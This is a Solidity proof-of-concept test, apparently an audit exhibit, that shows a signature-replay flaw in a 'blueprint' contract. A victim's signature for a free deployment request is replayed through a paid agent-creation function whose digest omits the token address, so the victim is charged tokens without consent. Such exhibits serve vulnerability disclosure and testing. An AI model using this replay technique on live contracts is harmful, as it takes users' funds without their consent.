// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9002_L03_r2 is ExhibitHarness {
    function exploit() internal override {
        // Owner sets up payment token and non-zero create-agent cost (normal setup)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim funds and approves the protocol (normal setup for agent creation)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim signs a deployment-request digest (intended for the free path)
        string memory base64Proposal = "proposal";
        string memory serverURL = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker (relayer) replays the same signature through the paid
        // createAgentWithTokenWithSig path. The digest does not bind tokenAddress,
        // so the victim is charged the create-agent cost they never agreed to.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            projectId, base64Proposal, address(0), serverURL, address(mockToken), sig
        );

        assertEq(mockToken.balanceOf(victim), 900e18, "victim not charged via signature replay");
    }
}
